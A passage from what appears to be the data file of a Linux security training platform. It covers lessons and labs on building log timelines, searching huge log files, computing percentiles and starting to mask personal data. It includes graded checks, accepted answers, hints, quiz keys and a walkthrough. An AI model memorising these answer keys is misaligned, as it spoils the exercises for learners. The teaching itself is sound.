`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to bring any log into one simple form</li>
<li>What to sum up and what to leave out</li>
<li>How to merge, sort and check a timeline</li>
<li>How to read it, and what to do with holes</li>
</ul>
<h2 id="s-why-a-timeline">Why a timeline</h2>
<p>Each system sees only its own piece. The gateway knows logins, the web server knows pages, the firewall knows bytes. None of them knows the story. A <strong>timeline</strong> puts all events into one list, sorted by time. In investigations, this is the most important document, because it answers the questions of everybody: when did it begin, what happened then, and is it over?</p>
<h2 id="s-one-form-for-all">One form for all</h2>
<p>Decide on a few columns, and bring every log into this form. This is called <strong>normalising</strong>. Four columns are enough for most cases:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Column</th>
<th>Holds</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>time</td>
<td>UTC, in ISO form</td>
<td><code>2026-11-18T02:15:04Z</code></td>
</tr>
<tr>
<td>source</td>
<td>Which log</td>
<td><code>auth</code></td>
</tr>
<tr>
<td>host</td>
<td>Which machine or account</td>
<td><code>gw01</code></td>
</tr>
<tr>
<td>event</td>
<td>What happened, short</td>
<td><code>Accepted password for martin</code></td>
</tr>
</tbody></table></div>
<p>If the time stands first and has the biggest unit first, then sorting the text is sorting by time. That is the whole trick.</p>
<p>Work in steps: one small file for each log, in a folder of its own. If one of them is wrong, you repeat only this one. The original logs are never changed.</p>
<h2 id="s-the-tool-for-each-kind">The tool for each kind</h2>
<p><strong>syslog</strong>: awk. The month is a word and the year is missing, so you write both yourself. The message starts at field 6 and has a different length each time, so a loop collects it:</p>
<pre><code>awk &#39;/martin/ &amp;&amp; /Accepted password|session/ {
         m = $6; for (i = 7; i &lt;= NF; i++) m = m &quot; &quot; $i
         print &quot;2026-11-&quot; $2 &quot;T&quot; $3 &quot;Z,auth,gw01,&quot; m }&#39; logs/auth.log
</code></pre>
<p><code>$2</code> is the day. For days before the 10th, use <code>sprintf(&quot;%02d&quot;, $2)</code>, otherwise the zero is missing.</p>
<p><strong>Web server</strong>: sed, with groups for the day, the year, the time, the request and the status.</p>
<pre><code>sed -E &#39;s/.*\\[([0-9]+)\\/Nov\\/([0-9]+):([0-9:]+) [^]]*\\] &quot;([^&quot;]*)&quot; ([0-9]+) .*/\\2-11-\\1T\\3Z,web,web01,\\4 \\5/&#39;
</code></pre>
<p><strong>JSON</strong>: jq. Build a list and join it with commas:</p>
<pre><code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;)
       | [.time, &quot;cloud&quot;, .user.name, .action + &quot; &quot; + .resource] | join(&quot;,&quot;)&#39; logs/cloud.json
</code></pre>
<p><code>@csv</code> is right as well, and needed if a value may contain a comma. It puts quotes around every text. Then all lines of the timeline should have them, or none, because <code>sort</code> also looks at the quotes.</p>
<p><strong>key=value</strong>: awk with <code>-F&#39;[ =]&#39;</code>, as in lab 7. The time is already right.</p>
<p><strong>Another time zone</strong>: a loop with <code>date</code>, as in lab 12.</p>
<h2 id="s-choose-and-sum-up">Choose and sum up</h2>
<p>A timeline with 50,000 lines is a log, not a timeline. For every event, ask: does it change the story?</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Take</th>
<th>Leave out</th>
</tr>
</thead>
<tbody><tr>
<td>The first and the last of a row of equal events</td>
<td>The 24 between them</td>
</tr>
<tr>
<td>Changes: login, new account, new file, download</td>
<td>Normal traffic</td>
</tr>
<tr>
<td>The end of something: logout, connection closed</td>
<td>Lines that only repeat another log</td>
</tr>
<tr>
<td>Holes in a log</td>
<td></td>
</tr>
</tbody></table></div>
<p>Write a row of equal events as one line with the beginning and the number:</p>
<pre><code>2026-11-18T02:14:02Z,auth,gw01,26 failed passwords for martin
</code></pre>
<p>In awk, <code>if (!n++) t = $3</code> keeps the time of the first line and counts at the same time.</p>
<h2 id="s-merge-and-check">Merge and check</h2>
<pre><code>(echo time,source,host,event; cat tl/*.csv | sort) &gt; timeline.csv
</code></pre>
<p>The brackets run both commands, one after the other, and send everything into one file. The header must not be sorted, so it is written first.</p>
<p>Then check your work:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Command</th>
</tr>
</thead>
<tbody><tr>
<td>Is everything in there?</td>
<td><code>wc -l tl/*.csv timeline.csv</code></td>
</tr>
<tr>
<td>Is every time in the right form?</td>
<td><code>grep -vE &#39;^[0-9-]+T[0-9:]+Z,&#39; timeline.csv</code> shows only the header</td>
</tr>
<tr>
<td>Is it in order?</td>
<td><code>tail -n +2 timeline.csv | sort -c</code></td>
</tr>
<tr>
<td>How does it look?</td>
<td>The Timeline Viewer on the desktop</td>
</tr>
</tbody></table></div>
<p>The Timeline Viewer draws one row for each source. It warns you about times without a zone and about lines in the wrong order. A click on a bar with several events zooms in.</p>
<p>To cut out a part, compare the time as text: <code>awk -F, &#39;$1 &gt;= &quot;2026-11-18T02:10&quot;&#39;</code>. This works because of the ISO form.</p>
<h2 id="s-read-the-story">Read the story</h2>
<p>Read slowly, from top to bottom, and ask at each line: how do I know this, and what must have happened before?</p>
<ul>
<li><strong>The first event is rarely the beginning.</strong> If a stranger already has a key, he got it somewhere. Look further back.</li>
<li><strong>A row that follows a row is not a proof.</strong> That something happened later does not mean that it happened because of it.</li>
<li><strong>The same second on two machines says nothing about the order.</strong> Clocks differ.</li>
<li><strong>A silence is an event.</strong> Write it down: from when to when, and which lines are missing.</li>
<li><strong>Separate what you know from what you suspect.</strong> &quot;A file with 4.8 MB was sent&quot; is known. &quot;The data are for sale&quot; is not.</li>
</ul>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/86/final" target="_blank" rel="noopener noreferrer">NIST SP 800-86: integrating forensic techniques into incident response</a></li>
<li><a href="https://plaso.readthedocs.io/" target="_blank" rel="noopener noreferrer">Plaso, a well-known tool that builds timelines from whole disks</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"14-big-files",title:"Big files without waiting",summary:"A log with 40,000 lines is the small sister of one with 400 million. Learn habits that work for both, find a bad half hour, and measure what users really feel.",track:"core",difficulty:"intermediate",estimated_minutes:50,tags:["linux","performance","logs","statistics"],objectives:["Look into a huge file without opening it","Take a fair sample","Split, pack and search in packed files","Use averages and percentiles"],standards:{nist:["SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["big"],start:"/home/learner/big",apps:["terminal","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: ops",body:"The real log of the booking API has 40 GB, and my editor died when I opened it. Here is one day in ~/big/requests.log to practise. Users say it was slow in the evening. Was it?",icon:"report"}},checks:[{id:"size",title:"Before you touch it: how big is `requests.log`, in a form for people?",detail:"For example `35K` or `1.2G`.",type:"answer_submitted",prompt:"Size",accept:["2.0M","2 MB","2M","2.0 MB"],see:{t:"Do not open it",id:"s-do-not-open-it"},near:[{k:"cmd",re:"^(cat|nano|vim?) ",fl:"",html:"Imagine 40 GB now. First ask how big it is, with <code>ls -lh</code>."},{k:"cmd",re:"^ls -l$",fl:"",html:"That is the number of bytes. With <code>-h</code>, it is easier to read."}],hints:["The long list of <code>ls</code> shows the size.","<code>-l</code> for long, <code>-h</code> for sizes that people can read.","<code>ls -lh requests.log</code> shows <strong>2.0M</strong>."],learnHtml:"Ask for the size before you do anything else. It costs nothing, and it decides which tools you can use. <code>-h</code> stands for human: K, M and G instead of a long number.",answer:{v:"2.0M"},titleHtml:"Before you touch it: how big is <code>requests.log</code>, in a form for people?",detailHtml:"For example <code>35K</code> or <code>1.2G</code>."},{id:"peek",title:"Look at the first and the last line only. When does the log end?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["08:35:36"],see:{t:"Do not open it",id:"s-do-not-open-it"},near:[{k:"cmd",re:"^cat ",fl:"",html:"40,000 lines run over your screen. <code>tail -n 1</code> is enough."}],hints:["One command for each end, with one line each.","<code>head -n 1 requests.log</code> and <code>tail -n 1 requests.log</code>.","The last line begins with 2026-11-18T<strong>08:35:36</strong>Z."],learnHtml:"<code>head</code> reads a few lines and stops. <code>tail</code> jumps to the end and does not read what is in between. So both answer at once, even with a file that does not fit into memory.",answer:{v:"08:35:36"},titleHtml:"Look at the first and the last line only. When does the log end?"},{id:"sample",title:"Take a fair sample: 100 random lines, saved to `~/sample.txt`",type:"simulated_state",condition:"lines(/home/learner/sample.txt, 100) && has(/home/learner/sample.txt, /^2026-11-1[78]T[\\d:]+Z \\d{3} c-\\d{4} /) && !sorted(/home/learner/sample.txt)",see:{t:"A fair sample",id:"s-a-fair-sample"},near:[{k:"if",cond:"lines(/home/learner/sample.txt, 100) && sorted(/home/learner/sample.txt)",html:"These lines are in order, so they come from one place. A fair sample comes from everywhere: <code>shuf -n 100</code>."},{k:"if",cond:"exists(/home/learner/sample.txt) && !lines(/home/learner/sample.txt, 100)",html:"It should have exactly 100 lines: <code>-n 100</code>."}],hints:["The command shuffles lines like cards.","<code>shuf</code> with <code>-n 100</code>.","<code>shuf -n 100 requests.log &gt; ~/sample.txt</code>"],learnHtml:"You want to know what the lines look like, not only the first ones. <code>shuf</code> picks lines from the whole file by chance, so quiet and busy hours are both in it.",answer:{cmds:["shuf -n 100 requests.log > ~/sample.txt"]},titleHtml:"Take a fair sample: 100 random lines, saved to <code>~/sample.txt</code>"},{id:"early",title:"Find the first line with the status 503, and let grep stop there. At what time was it?",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["06:24:55"],see:{t:"Cheap and expensive",id:"s-cheap-and-expensive"},near:[{k:"cmd",re:"^grep ' 503 ' \\S+ \\| head",fl:"",html:"This works too: <code>head</code> ends the pipe early. <code>-m 1</code> is the direct way."},{k:"cmd",re:"^grep -m ?1 503 ",fl:"",html:"This could also find 503 in the column with the milliseconds. Put spaces around it."}],hints:["There is an option that stops after a number of matches.","<code>-m 1</code> stops after the first one. Put spaces around 503, so that only the status counts.","<code>grep -m 1 &#39; 503 &#39; requests.log</code> shows the time <strong>06:24:55</strong>."],learnHtml:"If you need only the first match, grep does not have to read the rest. With a huge file, this is the difference between a blink and a coffee break.",answer:{v:"06:24:55"},titleHtml:"Find the first line with the status 503, and let grep stop there. At what time was it?"},{id:"clients",title:"How many different clients (column 3) are in the log? Do it with one awk program, without sorting",type:"answer_submitted",prompt:"Number",accept:["381"],see:{t:"Cheap and expensive",id:"s-cheap-and-expensive"},near:[{k:"cmd",re:"sort -u",fl:"",html:"Right, but expensive. Try it with awk: <code>!s[$3]++</code>."}],hints:["<code>!s[$3]++</code> is true for the first line of each client.","Count these lines with <code>{n++}</code>, and print the number at the <code>END</code>.","<code>awk &#39;!s[$3]++ {n++} END {print n}&#39; requests.log</code> prints <strong>381</strong>."],learnHtml:"<code>sort -u | wc -l</code> has to sort 40,000 lines, only to count. awk keeps a drawer for each client and reads the file once. With a billion lines, that is the difference between minutes and hours.",answer:{v:"381"},titleHtml:"How many different clients (column 3) are in the log? Do it with one awk program, without sorting"},{id:"loud",title:"Which client sends by far the most requests?",type:"answer_submitted",prompt:"Client",accept:["c-0417"],see:{t:"Cheap and expensive",id:"s-cheap-and-expensive"},near:[{k:"cmd",re:"^cut .*\\| sort \\| uniq -c",fl:"",html:"The result is right, but this sorts 40,000 lines. With awk, you sort only the summary."}],hints:["One array: <code>c[$3]++</code>. At the end, print all drawers.","Behind the program comes <code>| sort -rn | head -3</code>.","<code>awk &#39;{c[$3]++} END {for (k in c) print c[k], k}&#39; requests.log | sort -rn | head -3</code> begins with <strong>c-0417</strong>."],learnHtml:"First count, then sort: instead of 40,000 lines, <code>sort</code> gets only a few hundred. One client stands out. It could be a broken program that asks again and again, or somebody who collects data.",answer:{v:"c-0417"},titleHtml:"Which client sends by far the most requests?"},{id:"split",title:"Cut the log into pieces of 10,000 lines each: `~/parts/part_00`, `part_01` and so on",type:"simulated_state",condition:"lines(/home/learner/parts/part_00, 10000) && lines(/home/learner/parts/part_03, 10000) && gone(/home/learner/parts/part_04)",see:{t:"Split",id:"s-split"},near:[{k:"if",cond:"exists(/home/learner/parts/part_aa)",html:"These have letters. For numbers, add <code>-d</code>."},{k:"if",cond:"exists(/home/learner/parts/x00)",html:"Give the beginning of the names as the last word: <code>~/parts/part_</code>."},{k:"if",cond:"exists(/home/learner/big/part_00)",html:"The pieces are in the folder with the log. The task wants them in <code>~/parts</code>."},{k:"if",cond:"exists(/home/learner/parts/part_04)",html:"There should be only four pieces, with 10,000 lines each."}],hints:["<code>mkdir ~/parts</code>, then <code>split</code> with the number of lines.","<code>-l 10000 -d</code>, the name of the file, and the beginning of the new names: <code>~/parts/part_</code>.","<code>mkdir ~/parts</code>, then <code>split -l 10000 -d requests.log ~/parts/part_</code>"],learnHtml:"Pieces can be copied, sent, or worked on at the same time. <code>-d</code> gives them numbers. Make the folder first, because split does not do it.",answer:{cmds:["mkdir -p ~/parts","split -l 10000 -d requests.log ~/parts/part_"]},titleHtml:"Cut the log into pieces of 10,000 lines each: <code>~/parts/part_00</code>, <code>part_01</code> and so on"},{id:"worst",title:"Count the server errors (status 500 to 599) in every piece. Which piece is the bad one?",type:"answer_submitted",prompt:"Name of the piece",accept:["part_02","2","02","/home/learner/parts/part_02"],see:{t:"Split",id:"s-split"},near:[{k:"cmd",re:"grep -cE? '? ?5[0-9]",fl:"",html:"Numbers with a 5 also stand in the time and in the last column. Describe the place: <code> 5[0-9]{2} c-</code>."}],hints:["<code>grep -c</code> with all pieces: <code>~/parts/*</code>.","The status stands before the client: <code>&#39; 5[0-9]{2} c-&#39;</code> with <code>-E</code>.","<code>grep -cE &#39; 5[0-9]{2} c-&#39; ~/parts/*</code> shows by far the most errors for <strong>part_02</strong>."],learnHtml:"grep reads several files and prints a number for each. If one piece has thirty times as many errors as the others, you know where to look closer. This is how you search in something huge: divide, measure, choose, divide again.",answer:{v:"part_02"},titleHtml:"Count the server errors (status 500 to 599) in every piece. Which piece is the bad one?"},{id:"hour",title:"In which hour did most of these errors happen?",detail:"Two digits, for example `07`.",type:"answer_submitted",prompt:"Hour",accept:["21"],see:{t:"Cheap and expensive",id:"s-cheap-and-expensive"},near:[],hints:["Condition: <code>$2 &gt;= 500</code>. Count per hour.","The hour is <code>substr($1, 12, 2)</code>.","<code>awk &#39;$2 &gt;= 500 {c[substr($1, 12, 2)]++} END {for (h in c) print c[h], h}&#39; requests.log | sort -rn | head</code> begins with the hour <strong>21</strong>."],learnHtml:"Now one step closer. The hour stands in the first column, from character 12 on. So the users were right: something happened in the evening, and it lasted a little more than an hour.",answer:{v:"21"},titleHtml:"In which hour did most of these errors happen?",detailHtml:"Two digits, for example <code>07</code>."},{id:"avg",title:"Column 6 is the time of each answer in milliseconds. Which path is the slowest on average?",type:"answer_submitted",prompt:"Path",accept:["/api/report","api/report","report"],see:{t:"Average and percentile",id:"s-average-and-percentile"},near:[{k:"ans",v:"/api/invoice",html:"That is the second one. Sort by number, with <code>sort -rn</code>."}],hints:["<code>s[$5] += $6</code> and <code>n[$5]++</code>.","At the end: <code>for (p in s) print s[p] / n[p], p</code>, and sort.","<code>awk &#39;{s[$5] += $6; n[$5]++} END {for (p in s) print s[p] / n[p], p}&#39; requests.log | sort -rn</code> begins with <strong>/api/report</strong>."],learnHtml:"One array adds up the milliseconds, another one counts the requests. At the end, you divide. A slow path is not always a problem: a report may take a second, a login should not.",answer:{v:"/api/report"},titleHtml:"Column 6 is the time of each answer in milliseconds. Which path is the slowest on average?"},{id:"p95",title:"95 of 100 requests were answered within how many milliseconds?",detail:"Sort the 40,000 times. The value in line 38,000 is the answer.",type:"answer_submitted",prompt:"Milliseconds",accept:["444"],see:{t:"Average and percentile",id:"s-average-and-percentile"},near:[{k:"cmd",re:"sort \\| sed -n '?38000p",fl:"",html:"Sort as numbers: <code>sort -n</code>. Otherwise 9 comes after 1000."},{k:"cmd",re:"sort -rn .*38000p",fl:"",html:"That is the other end of the list. Smallest first: <code>sort -n</code>."}],hints:["Print only column 6, and sort it by number.","<code>sed -n &#39;38000p&#39;</code> prints exactly this line.","<code>awk &#39;{print $6}&#39; requests.log | sort -n | sed -n &#39;38000p&#39;</code> prints <strong>444</strong>."],learnHtml:"The average of this log is about 130 ms, which sounds good. But 2,000 requests took much longer. The 95th percentile shows where the slow ones begin. That is why providers promise percentiles, and not averages.",answer:{v:"444"},titleHtml:"95 of 100 requests were answered within how many milliseconds?",detailHtml:"Sort the 40,000 times. The value in line 38,000 is the answer."},{id:"pack",title:"Pack the log with gzip, and keep the original",type:"simulated_state",condition:"exists(/home/learner/big/requests.log.gz) && exists(/home/learner/big/requests.log)",see:{t:"Packed files",id:"s-packed-files"},near:[{k:"if",cond:"gone(/home/learner/big/requests.log)",html:"Without <code>-k</code>, the original is gone. Bring it back with <code>gunzip -k requests.log.gz</code>."}],hints:["There is an option that keeps the original.","It is <code>-k</code>, for keep.","<code>gzip -k requests.log</code>. Look at the sizes with <code>ls -lh</code>."],learnHtml:"Lines of a log are similar, so they shrink a lot. <code>gzip</code> normally replaces the original. With <code>-k</code>, it stays. Keep that in mind on a full disk: for a moment, you need room for both.",answer:{cmds:["gzip -k requests.log"]},titleHtml:"Pack the log with gzip, and keep the original"},{id:"zcount",title:"Count the lines with status 503 in the **packed** file",type:"answer_submitted",prompt:"Number",accept:["459"],see:{t:"Packed files",id:"s-packed-files"},near:[{k:"cmd",re:"^grep .*\\.gz",fl:"",html:"These are packed bytes. Use <code>zgrep</code>."},{k:"cmd",re:"^(gunzip|gzip -d)",fl:"",html:"Not needed. <code>zgrep</code> reads the packed file directly."}],hints:["grep for packed files has another name.","<code>zgrep</code> knows <code>-c</code> too.","<code>zgrep -c &#39; 503 &#39; requests.log.gz</code> prints <strong>459</strong>."],learnHtml:"You do not have to unpack anything. The disk reads only a seventh of the bytes, and the processor does the rest. With old logs, this is the normal way to search.",answer:{v:"459"},titleHtml:"Count the lines with status 503 in the <strong>packed</strong> file"}],flags:[],quiz:[{id:"q1",prompt:"Why is `head -n 5` fast, even with a file of 40 GB?",options:["It looks at a copy","Linux keeps the first lines of every file in memory","It reads the start and then stops","It sorts the file only once and remembers the result for later"],correct:2,explanation:"So do `grep -m 1` and `sed 5q`. Programs that need the end or everything have to read more.",promptHtml:"Why is <code>head -n 5</code> fast, even with a file of 40 GB?",optionsHtml:["It looks at a copy","Linux keeps the first lines of every file in memory","It reads the start and then stops","It sorts the file only once and remembers the result for later"],explHtml:"So do <code>grep -m 1</code> and <code>sed 5q</code>. Programs that need the end or everything have to read more."},{id:"q2",prompt:"Which of these needs the most time and disk space with a huge file?",options:["`wc -l`","`tail -n 10`","`sort`","`grep -c`"],correct:2,explanation:"sort has to see every line before it can print the first one, and writes temporary files to the disk. So filter first, sort last.",promptHtml:"Which of these needs the most time and disk space with a huge file?",optionsHtml:["<code>wc -l</code>","<code>tail -n 10</code>","<code>sort</code>","<code>grep -c</code>"],explHtml:"sort has to see every line before it can print the first one, and writes temporary files to the disk. So filter first, sort last."},{id:"q3",prompt:"The average answer takes 100 ms, but many users complain. What could explain that?",options:["100 ms is far too slow for a website","A few answers are very slow, and an average hides them","The users are wrong, because the average is exact","The average was calculated with awk and not with sort"],correct:1,explanation:"Look at the 95th or 99th percentile. If one page needs 30 requests, nearly every user meets a slow one.",promptHtml:"The average answer takes 100 ms, but many users complain. What could explain that?",optionsHtml:["100 ms is far too slow for a website","A few answers are very slow, and an average hides them","The users are wrong, because the average is exact","The average was calculated with awk and not with sort"],explHtml:"Look at the 95th or 99th percentile. If one page needs 30 requests, nearly every user meets a slow one."},{id:"q4",prompt:"`head -n 1000` is a bad sample of a log. Why?",options:["1000 lines are too few for any kind of statement","It shows only the first minutes, not the whole day","It changes the order","head skips empty lines"],correct:1,explanation:"`shuf -n 1000` takes lines from everywhere. For the question how something began, the first lines are right, of course.",promptHtml:"<code>head -n 1000</code> is a bad sample of a log. Why?",optionsHtml:["1000 lines are too few for any kind of statement","It shows only the first minutes, not the whole day","It changes the order","head skips empty lines"],explHtml:"<code>shuf -n 1000</code> takes lines from everywhere. For the question how something began, the first lines are right, of course."},{id:"q5",prompt:"In `sort log | uniq -c | grep admin`, what would you change for a big file?",options:["Replace the pipe by files on the disk, one after the other","Put grep first, so that sort gets fewer lines","Use `cat log |` in front, to make it readable","Nothing, the order has no influence on the time"],correct:1,explanation:"Every line that you throw away early costs nothing later. The result is the same.",promptHtml:"In <code>sort log | uniq -c | grep admin</code>, what would you change for a big file?",optionsHtml:["Replace the pipe by files on the disk, one after the other","Put grep first, so that sort gets fewer lines","Use <code>cat log |</code> in front, to make it readable","Nothing, the order has no influence on the time"],explHtml:"Every line that you throw away early costs nothing later. The result is the same."}],groups:[{title:"Look, but do not open",checks:["size","peek","sample","early"]},{title:"Count without sorting",checks:["clients","loud"]},{title:"Divide",checks:["split","worst","hour"]},{title:"What users feel",checks:["avg","p95"]},{title:"Pack it",checks:["pack","zcount"]}],walk:`<ol>
<li><code>ls -lh requests.log</code></li>
<li><code>head -n 1 requests.log; tail -n 1 requests.log</code></li>
<li><code>shuf -n 100 requests.log &gt; ~/sample.txt</code></li>
<li><code>grep -m 1 &#39; 503 &#39; requests.log</code></li>
<li><code>awk &#39;!s[$3]++ {n++} END {print n}&#39; requests.log</code></li>
<li><code>awk &#39;{c[$3]++} END {for (k in c) print c[k], k}&#39; requests.log | sort -rn | head -3</code></li>
<li><code>mkdir ~/parts</code>, <code>split -l 10000 -d requests.log ~/parts/part_</code></li>
<li><code>grep -cE &#39; 5[0-9]{2} c-&#39; ~/parts/*</code></li>
<li><code>awk &#39;$2 &gt;= 500 {c[substr($1, 12, 2)]++} END {for (h in c) print c[h], h}&#39; requests.log | sort -rn</code></li>
<li>The average per path</li>
<li><code>awk &#39;{print $6}&#39; requests.log | sort -n | sed -n &#39;38000p&#39;</code></li>
<li><code>gzip -k requests.log</code></li>
<li><code>zgrep -c &#39; 503 &#39; requests.log.gz</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How to look into a file that no editor can open</li>
<li>Which commands are cheap, and which ones are expensive</li>
<li>How to split, pack and sample</li>
<li>Why an average can lie, and what a percentile is</li>
</ul>
<h2 id="s-do-not-open-it">Do not open it</h2>
<p>An editor loads the whole file into memory. With 40 GB, that ends badly, sometimes for the whole server. First ask how big it is, then take small looks:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Reads</th>
</tr>
</thead>
<tbody><tr>
<td><code>ls -lh file</code></td>
<td>Nothing, only the entry of the file</td>
</tr>
<tr>
<td><code>head -n 5 file</code></td>
<td>Only the beginning, then it stops</td>
</tr>
<tr>
<td><code>tail -n 5 file</code></td>
<td>Only the end. It jumps there</td>
</tr>
<tr>
<td><code>less file</code></td>
<td>Page by page. <code>q</code> quits, <code>/word</code> searches, <code>G</code> goes to the end</td>
</tr>
<tr>
<td><code>wc -l file</code></td>
<td>Everything, but it is fast</td>
</tr>
</tbody></table></div>
<p>In this lab, the file has 40,000 lines. All commands work the same with 400 million, only the waiting is different.</p>
<h2 id="s-cheap-and-expensive">Cheap and expensive</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>Examples</th>
<th>With a file 10 times as big</th>
</tr>
</thead>
<tbody><tr>
<td>Stops early</td>
<td><code>head</code>, <code>grep -m 1</code>, <code>sed 5q</code></td>
<td>The same time</td>
</tr>
<tr>
<td>Reads once, remembers little</td>
<td><code>grep</code>, <code>wc</code>, <code>cut</code>, <code>awk</code></td>
<td>10 times the time</td>
</tr>
<tr>
<td>Must see everything first</td>
<td><code>sort</code>, <code>tac</code></td>
<td>More than 10 times, and much disk space</td>
</tr>
</tbody></table></div>
<p>From this follow a few habits:</p>
<ol>
<li><strong>Filter first.</strong> <code>grep</code> early in the pipe makes everything behind it faster.</li>
<li><strong>Sort last.</strong> Count with an array in awk, and sort only the short result.</li>
<li><strong>Cut early.</strong> If you need two columns, throw the others away before sorting.</li>
<li><strong>No useless cat.</strong> <code>grep x file</code> is better than <code>cat file | grep x</code>.</li>
<li><strong>Do not read twice.</strong> One awk program can answer five questions in one run.</li>
</ol>
<p><code>LC_ALL=C sort</code> compares bytes and not letters of a language. With big files, this is often several times faster, for grep too. The order is then a little different: capital letters come before small ones.</p>
<p><code>time</code> in front of a command shows how long it took. <code>real</code> is the time on the clock.</p>
<h2 id="s-a-fair-sample">A fair sample</h2>
<p>To get a feeling for the data, a few hundred lines are enough. But not the first ones: they show only the first minutes. <code>shuf -n 100 file</code> takes 100 random lines from everywhere.</p>
<p>A sample answers &quot;what kinds of lines are there&quot; and &quot;about how many percent&quot;. It does not find the one rare line that you need. For that, search the whole file.</p>
<h2 id="s-split">Split</h2>
<pre><code>split -l 10000 -d requests.log ~/parts/part_
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Means</th>
</tr>
</thead>
<tbody><tr>
<td><code>-l 10000</code></td>
<td>10,000 lines for each piece</td>
</tr>
<tr>
<td><code>-b 100M</code></td>
<td>100 MB for each piece. It may cut a line in the middle</td>
</tr>
<tr>
<td><code>-d</code></td>
<td>Number the pieces: 00, 01 ... Without it: aa, ab ...</td>
</tr>
<tr>
<td>The last word</td>
<td>The beginning of the names</td>
</tr>
</tbody></table></div>
<p><code>cat part_*</code> puts them together again, because the names are in order.</p>
<p>Small pieces can be worked on <strong>at the same time</strong>, one for each processor. <code>xargs -P 4</code> starts up to four programs at once:</p>
<pre><code>ls ~/parts/part_* | xargs -P 4 -n 1 grep -c ERROR
</code></pre>
<p>On a real machine, the results then come in any order: the fastest piece first. In this simulation, they run one after the other.</p>
<h2 id="s-packed-files">Packed files</h2>
<p>Logs shrink a lot, because their lines are so similar. A tenth of the size is normal.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Command</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>gzip file</code></td>
<td>Pack. The original disappears</td>
</tr>
<tr>
<td><code>gzip -k file</code></td>
<td>Pack, and keep the original</td>
</tr>
<tr>
<td><code>gzip -l file.gz</code></td>
<td>Show both sizes</td>
</tr>
<tr>
<td><code>zcat</code>, <code>zgrep</code>, <code>zless</code></td>
<td>Read without unpacking to the disk</td>
</tr>
</tbody></table></div>
<p>Reading a packed file is often even faster than the original, because the disk has less to do. A newer tool, <code>zstd</code>, is much quicker with the same result. You may meet <code>.zst</code> files, with <code>zstdcat</code> and <code>zstdgrep</code>.</p>
<h2 id="s-average-and-percentile">Average and percentile</h2>
<p>Ten requests take 10, 10, 10, 10, 10, 10, 10, 10, 10 and 910 ms. The <strong>average</strong> is 100 ms. But nobody had to wait 100 ms: nine were quick, and one was terrible. For the question &quot;how does it feel&quot;, another number is better.</p>
<p>Sort all values. The one in the middle is the <strong>median</strong>: half of the requests were faster. The value after 95 of 100 is the <strong>95th percentile</strong>, p95 for short. It says: 95 percent were at least this fast, and 5 percent were slower.</p>
<pre><code>awk &#39;{print $6}&#39; requests.log | sort -n | sed -n &#39;38000p&#39;
</code></pre>
<p>95 percent of 40,000 is 38,000. So this is the line that you need. For the median, take line 20,000.</p>
<p>An average per group, for example per path, is two arrays in awk: one for the sum and one for the number.</p>
<pre><code>awk &#39;{s[$5] += $6; n[$5]++} END {for (p in s) print s[p] / n[p], p}&#39; requests.log | sort -rn
</code></pre>
<h2 id="s-when-a-program-is-still-running">When a program is still running</h2>
<p><code>Ctrl+C</code> stops it. <code>tail -f file</code> shows new lines as they come. If you expect a long wait on a server, start the work in <code>tmux</code>, so that it goes on when your connection breaks. And run heavy work with <code>nice</code>, so that the service on this machine does not suffer from your curiosity.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.gnu.org/software/coreutils/manual/html_node/split-invocation.html" target="_blank" rel="noopener noreferrer">GNU coreutils: split</a></li>
<li><a href="https://research.google/pubs/the-tail-at-scale/" target="_blank" rel="noopener noreferrer">The tail at scale, by Jeffrey Dean and Luiz Barroso</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"15-masking",title:"Clean before you share",summary:"A software company needs your logs to find a bug. They do not need your customers. Mask, replace and round, and learn why a hash is not a hiding place.",track:"core",difficulty:"advanced",estimated_minutes:55,tags:["privacy","sed","awk","gdpr","logs"],objectives:["Find personal data and secrets in a log","Mask values and keep the log useful","Replace names consistently","Notice when anonymous data are not anonymous"],standards:{nist:["SP 800-122","SP 800-188"],cwe:["CWE-532","CWE-598","CWE-359"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["mask"],apps:["terminal","tester","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"The support of the booking software wants ~/app.log, ~/logins.csv and our staff survey. Put clean versions into ~/share, please. Nothing in there may point to a person. Martin says hashing is enough. Is it?",icon:"report"}},checks:[{id:"mails",title:"First find out what is in there. How many different mail addresses appear in `app.log`?",type:"answer_submitted",prompt:"Number",accept:["6","six"],see:{t:"What is in your logs?",id:"s-what-is-in-your-logs"},near:[{k:"cmd",re:"^grep -c @",fl:"",html:"That counts lines. Print only the addresses with <code>-o</code>, and then each one once."}],hints:["Which characters can stand before and behind the <code>@</code>?","<code>[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+</code> with <code>-oE</code>. Then each one only once.","<code>grep -oE &#39;[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+&#39; app.log | sort -u | wc -l</code> prints <strong>6</strong>."],learnHtml:"You cannot hide what you have not found. Mail addresses are easy to recognise: some characters, an <code>@</code>, some more characters. <code>grep -o</code> prints only the matches, and then you count each one once.",answer:{v:"6"},titleHtml:"First find out what is in there. How many different mail addresses appear in <code>app.log</code>?"},{id:"secret",title:"Something worse is in there too: a password, in one single line. Which 